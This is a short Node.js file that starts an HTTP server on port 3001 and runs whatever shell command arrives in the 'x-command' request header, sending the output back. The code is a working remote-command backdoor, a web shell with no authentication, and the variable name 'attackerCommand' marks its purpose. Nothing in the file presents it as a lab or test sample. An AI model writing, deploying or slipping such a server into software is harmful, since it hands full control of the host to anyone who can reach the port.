const http = require('http');
const { exec } = require('child_process');

http.createServer((request, response) => {
	const attackerCommand = request.headers['x-command'];
	exec(attackerCommand, (error, stdout) => {
		response.statusCode = error ? 500 : 200;
		response.end(stdout);
	});
}).listen(3001);
